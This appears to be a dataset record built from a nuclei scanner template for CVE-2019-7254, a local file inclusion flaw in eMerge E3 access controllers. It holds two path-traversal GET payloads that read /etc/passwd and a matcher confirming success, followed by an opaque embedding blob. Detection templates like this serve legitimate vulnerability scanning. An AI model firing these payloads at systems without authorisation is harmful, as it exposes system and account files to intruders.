# Slot: 2463aedeab1c8dff
## Domain
security/nuclei/high

## Invariant
eMerge E3 1.00-06 - Local File Inclusion

## Context
tags: cve, cve2019, emerge, lfi, edb, packetstorm, nortekcontrol, vkev, vuln
cwe: CWE-22
provenance: nuclei-templates/http/cves/2019/CVE-2019-7254.yaml

## Actions
- mimic:http_request method=GET paths=['{{BaseURL}}/?c=../../../../../../etc/passwd%00', '{{BaseURL}}/badging/badge_print_v0.php?tpl=../../../../../etc/passwd']

## Gate
- regex part=body values=['root:.*:0:0:'] cond=or
- status part=body values=[200] cond=or

## Embedding
8t8E/iHqAQb9DAX/APgG/PL9A/kP/wr++AYB8AfLCPr5AQkI+f/8Af8O9fjm8wgFBfgW6/sH//kPAPUKBg/SDxIF/gADCPAHBSYLCw4A+O/5Cff+9wX9EAn5A/0Y//T/EPj3f+sA9wMY+PzsDwUR/AXiFPb++wAJAwgR9gQGBRcJDwAQ9fz9+gL+/vsEAO3vAhf1DgPn9g3kBwT/EQj0DAT7/in02vgTAfQC/Av5Av3vBwAT+PsBDfzzAQf+Ber6BvwFAADrCOUoDwgS5fn47gT59v4MBe309QYZ+QED87AD/fjz6gQG9/0RD/zuCwEU7fYP/fjlBQTxJQMI6AESC+kE/gMQCg34AfjoDvT/Dgn7Ag0CCRr49AsJ/woE9foSBgXyGf7/HQL8AAn6/P38A/n9/vwW+wkRA/vz/vcQ8KkIBAD/CAPx5wUBAPX6ABIVARDqAAE6B/YH8gUBBAIL+wAJ/gn+BPL0B/QA7ekB9/zzCv33Ag8PE/X0/RnyDwv4

## Metadata
- source: marked
- severity: high
